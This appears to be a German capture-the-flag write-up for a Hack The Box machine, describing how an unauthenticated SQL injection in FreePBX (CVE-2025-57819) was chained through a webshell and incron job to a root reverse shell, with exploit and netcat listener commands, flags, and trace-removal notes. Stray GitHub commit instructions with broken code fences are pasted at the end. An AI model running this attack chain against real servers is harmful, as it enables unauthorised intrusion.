## 🎯 Übersicht
- **Maschine:** Connected
- **Betriebssystem:** Sangoma Linux (CentOS 7 basiert)
- **Schwierigkeitsgrad:** Easy/Medium
- **Schwachstelle:** CVE-2025-57819 (Unauthenticated SQL Injection in FreePBX)
- **Ergebnis:** Vollständiger Root-Zugriff (User & Root Flags erbeutet)

## 🔍 1. Reconnaissance (Aufklärung)
Zuerst wurde die Ziel-IP (`10.129.232.175`) mit Nmap gescannt:

```bash
nmap -sCV 10.129.232.175
```
Ergebnis:

Port 22 (SSH): OpenSSH 7.4

Port 80/443 (HTTP/HTTPS): Apache httpd 2.4.6 (CentOS) mit PHP 7.4.16

Der Webserver leitete auf connected.htb weiter. Dies wurde in der /etc/hosts-Datei eingetragen.


Die Analyse der Webanwendung zeigte, dass es sich um eine FreePBX-Instanz handelt.


💥 2. Ausnutzung der Schwachstelle (Exploitation)

Die Maschine war anfällig für CVE-2025-57819, einer unauthentifizierten SQL-Injection im checkPasswordReminder-Endpunkt (/admin/ajax.php?module=userman&command=checkPasswordReminder).

Anstatt die SQL-Injection manuell auszunutzen, wurde ein öffentlicher Proof-of-Concept (PoC) verwendet, der die gesamte Angriffskette automatisiert:

SQL-Injection: Erstellt einen neuen Admin-Benutzer oder injiziert einen Cronjob.

Cronjob: Legt eine PHP-Webshell im Web-Verzeichnis ab.

Webshell: Führt Befehle als Benutzer asterisk aus.

Privilegieneskalation: Nutzt incron (Dateiüberwachung), um ein Skript als root auszuführen.


🛠️ Vorbereitung des Exploits

Da das System keine systemweiten pip-Installationen erlaubte, wurde eine virtuelle Python-Umgebung erstellt:
   
    ```bash
    python3 -m venv venv
    source venv/bin/activate
    pip install requests urllib3
    ```

🚀 Ausführung

Das Exploit-Skript wurde mit der Ziel-URL, der eigenen IP (tun0) und dem Listener-Port ausgeführt:
    
    ```bash
    python3 CVE-2025-57819.py connected.htb 10.10.16.96 4444

Gleichzeitig lauschte ein Netcat-Listener auf Port 4444:

    ```bash
    nc -lvnp 4444


Der Exploit führte die SQL-Injection erfolgreich durch, platzierte die Webshell und triggerte den Incron-Job. Innerhalb weniger Sekunden kam die Root-Shell auf dem Listener an.


🏁 3. Flags

Nach dem Erhalt der Root-Shell wurden die Flags ausgelesen:

User Flag: 9edbce19b54df5e6b5cbc88765ccadaa

Root Flag: 4e5a680e68c239b5198a1fa5826c0328


🧹 4. Aufräumen

Die während des Angriffs erstellte Webshell (shell.php) wurde manuell entfernt, um keine Spuren zu hinterlassen.
📝 Fazit

Die Maschine "Connected" demonstriert die Gefahr von ungepatchten Webanwendungen (FreePBX) und der Verkettung von Schwachstellen (SQLi -> RCE -> Root). Die Nutzung von incron für die Privilegieneskalation ist ein klassisches Szenario in Linux-Umgebungen, die Dateiüberwachungssysteme einsetzen.

Tools: Nmap, Git, Python (venv), Netcat, Curl.


### 💾 Schritt 3: Speichern (Commit)
Scrolle nach unten auf der Seite. 
1. Unter "Commit changes" kannst du eine Nachricht eingeben, z.B. `Initial commit: Connected HTB Writeup`.
2. Klicke auf den grünen Button **"Commit changes"**.

    ```bash
    ### 🖼️ Schritt 4 (Optional): Screenshots hinzufügen
    Deine anderen Repos (wie Unclaimed) haben oft Bilder. Wenn du deine Terminal-Screenshots (Exploit-Erfolg und Root-Shell) im       Repository haben willst:
    1. Klicke im Repository auf **"Add file"** -> **"Upload files"**.
    2. Lade deine Bilder hoch (z.B. `exploit.png` und `shell.png`).
    3. Gehe zurück zur `README.md`, klicke auf Bearbeiten und füge ganz unten folgenden Code ein:
    ```markdown
    ## 📸 Screenshots
    ![SQLi Confirmed](exploit.png)
    ![Root Shell](shell.png)










    
